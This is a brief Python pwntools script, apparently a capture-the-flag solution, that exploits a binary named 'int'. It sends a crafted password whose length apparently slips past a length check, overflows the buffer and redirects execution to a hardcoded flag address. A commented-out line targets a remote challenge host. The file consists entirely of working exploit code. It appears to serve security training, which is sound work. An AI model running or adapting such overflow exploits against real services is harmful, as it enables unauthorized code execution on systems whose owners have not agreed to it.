from pwn import*
p=process('./int')
#p=remote('61.147.171.103',53227)

ret_flag=0x0804868B

p.recvuntil("choice")
p.sendline("1")
p.recvuntil("username")
p.sendline("hihi")
p.recvuntil("passwd")

payload=b'a'*0x18+p32(ret_flag)+b'a'*(256-0x18+3)
p.sendline(payload)
p.interactive()


